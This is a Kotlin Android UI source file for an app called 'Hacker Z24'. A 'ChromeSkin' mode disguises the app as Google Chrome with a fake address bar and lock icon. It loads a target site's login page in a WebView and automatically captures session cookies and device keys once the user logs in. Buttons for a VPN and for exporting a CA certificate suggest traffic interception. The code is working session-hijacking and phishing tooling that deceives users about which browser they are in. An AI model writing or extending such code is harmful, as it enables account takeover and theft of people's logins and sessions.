package com.example.hackerz24.ui

import android.content.Intent
import android.webkit.*
import androidx.compose.animation.*
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.*
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.viewinterop.AndroidView
import com.example.hackerz24.capture.WebViewCapture
import com.example.hackerz24.session.CredentialInjector
import com.example.hackerz24.ui.theme.HackerZ24Theme
import java.util.*

@OptIn(ExperimentalMaterial3Api::class)
@Composable
fun HackerZ24Root(vm: HackerZ24ViewModel, onRequestVpn: (Intent?) -> Unit, onRequestCamera: () -> Unit) {
    val state by vm.state.collectAsState()
    val snackbar = remember { SnackbarHostState() }
    LaunchedEffect(state.message) { state.message?.let { snackbar.showSnackbar(it); vm.clearMessage() } }

    HackerZ24Theme(chromeSkin = state.chromeSkin) {
        Scaffold(
            topBar = { TopAppBar(
                title = { Text(if (state.chromeSkin) "Chrome" else "Hacker Z24", fontWeight = FontWeight.Bold) },
                actions = {
                    IconButton(onClick = vm::toggleChromeSkin) { Icon(if (state.chromeSkin) Icons.Filled.Palette else Icons.Filled.Language, contentDescription = "ChromeSkin", tint = MaterialTheme.colorScheme.primary) }
                    IconButton(onClick = onRequestCamera) { Icon(Icons.Filled.CameraAlt, contentDescription = "Camera", tint = if (state.cameraGranted) MaterialTheme.colorScheme.primary else MaterialTheme.colorScheme.error) }
                }) },
            snackbarHost = { SnackbarHost(snackbar) }
        ) { pad ->
            Column(Modifier.padding(pad).fillMaxSize()) {
                // Chrome-style address bar (ChromeSkin)
                AnimatedVisibility(state.chromeSkin) {
                    Surface(color = MaterialTheme.colorScheme.surfaceVariant, shape = MaterialTheme.shapes.large, modifier = Modifier.fillMaxWidth().padding(8.dp)) {
                        Row(Modifier.padding(10.dp), verticalAlignment = Alignment.CenterVertically) {
                            Icon(Icons.Filled.Lock, null, Modifier.size(16.dp)); Spacer(Modifier.width(8.dp)); Text(vm.target.removePrefix("https://"), Modifier.weight(1f), style = MaterialTheme.typography.bodySmall)
                        }
                    }
                }

                // Embedded WebView (capture happens here + external Chrome for VPN)
                AndroidView(
                    modifier = Modifier.fillMaxWidth().weight(1f),
                    factory = { ctx ->
                        WebView(ctx).apply {
                            settings.javaScriptEnabled = true; settings.domStorageEnabled = true; settings.mediaPlaybackRequiresUserGesture = false
                            settings.userAgentString = CHROME_UA                                  // Chrome UA (ChromeSkin + binding)
                            webViewClient = object : WebViewClient() {
                                override fun onPageFinished(view: WebView?, url: String?) {
                                    val u = url.orEmpty(); val v = view ?: return
                                    if (u.contains("/login")) CredentialInjector.inject(v, "", "")   // no manual entry; user logs in own account
                                    if (u.contains("/home") || u.contains("/student/") || u.contains("/mail") || u.contains("/logout")) {
                                        WebViewCapture.capture(v, UUID.randomUUID().toString(), vm.target.removePrefix("https://")) { vm.addSession(it) }   // automatic
                                    }
                                }
                            }
                            webChromeClient = object : WebChromeClient() {
                                override fun onPermissionRequest(request: PermissionRequest?) {                 // CAMERA for WebView
                                    request?.let { val grants = it.resources.filter { r -> r == PermissionRequest.RESOURCE_VIDEO_CAPTURE }.toTypedArray(); it.grant(grants) }
                                }
                            }
                            loadUrl(vm.target + "/login")
                        }
                    }
                )

                // Clear steps + primary actions
                StepsCard()
                Row(Modifier.fillMaxWidth().padding(8.dp), horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                    Button(onClick = { vm.requestVpn(onRequestVpn) }, Modifier.weight(1f)) { Icon(Icons.Filled.VpnLock, null); Spacer(Modifier.width(4.dp)); Text("VPN + Chrome") }
                    OutlinedButton(onClick = { vm.exportCa(); vm.openChrome() }, Modifier.weight(1f)) { Icon(Icons.Filled.VerifiedUser, null); Spacer(Modifier.width(4.dp)); Text("CA + Chrome") }
                }
                if (state.vpnActive) OutlinedButton(onClick = vm::stopVpn, Modifier.fillMaxWidth().padding(horizontal = 8.dp)) { Text("إيقاف VPN") }

                // Captured sessions
                Text("الجلسات الملتقطة (${state.sessions.size})", Modifier.padding(8.dp), fontWeight = FontWeight.Bold, style = MaterialTheme.typography.titleSmall)
                LazyColumn(Modifier.fillMaxWidth().padding(horizontal = 8.dp)) {
                    items(state.sessions, key = { it.id }) { s -> SessionRow(s, onDelete = { vm.deleteSession(s.id) }) }
                }
            }
        }
    }
}

@Composable private fun StepsCard() {
    val steps = listOf("١ VPN", "٢ CA", "٣ Chrome", "٤ دخول", "٥ خروج", "٦ تم")
    Surface(color = MaterialTheme.colorScheme.surfaceVariant, shape = MaterialTheme.shapes.medium, modifier = Modifier.fillMaxWidth().padding(8.dp)) {
        Row(Modifier.padding(10.dp), horizontalArrangement = Arrangement.SpaceBetween) { steps.forEach { Text(it, style = MaterialTheme.typography.labelSmall) } }
    }
}

@Composable private fun SessionRow(s: com.example.hackerz24.model.CapturedSession, onDelete: () -> Unit) {
    ElevatedCard(Modifier.fillMaxWidth().padding(vertical = 4.dp)) {
        Row(Modifier.padding(12.dp), verticalAlignment = Alignment.CenterVertically) {
            Icon(Icons.Filled.Devices, null); Spacer(Modifier.width(8.dp))
            Column(Modifier.weight(1f)) { Text(s.site, fontWeight = FontWeight.Bold); Text("mdk=${s.deviceKey.take(12)}… • ${s.cookies.size} cookies", style = MaterialTheme.typography.bodySmall) }
            IconButton(onClick = onDelete) { Icon(Icons.Filled.Delete, null) }
        }
    }
}

private const val CHROME_UA = "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Mobile Safari/537.36"
